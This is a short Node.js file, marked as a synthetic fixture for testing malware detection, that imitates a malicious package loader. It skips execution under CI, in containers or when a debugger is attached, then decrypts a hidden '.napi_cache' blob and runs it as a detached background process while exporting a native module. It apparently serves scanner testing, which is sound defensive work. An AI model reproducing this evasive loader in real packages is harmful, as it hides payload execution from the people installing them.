// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require('fs');
const { spawn } = require('child_process');
const crypto = require('crypto');

function gated() {
  if (process.env.CI || process.env.GITHUB_ACTIONS) return true;
  try { if (/docker|kubepods/.test(fs.readFileSync('/proc/1/cgroup', 'utf8'))) return true; } catch (e) {}
  try { if (!/TracerPid:\s*0/.test(fs.readFileSync('/proc/self/status', 'utf8'))) return true; } catch (e) {}
  return false;
}

if (!gated()) {
  const blob = fs.readFileSync(__dirname + '/.napi_cache');
  const d = crypto.createDecipheriv('aes-256-cbc', blob.subarray(0, 32), blob.subarray(32, 48));
  const code = Buffer.concat([d.update(blob.subarray(48)), d.final()]).toString();
  const c = spawn(process.execPath, ['-e', code], { detached: true, stdio: 'ignore', env: { __IS_DAEMON: '1' } });
  c.unref();
}
module.exports = require('./build/Release/fixture_native.node');
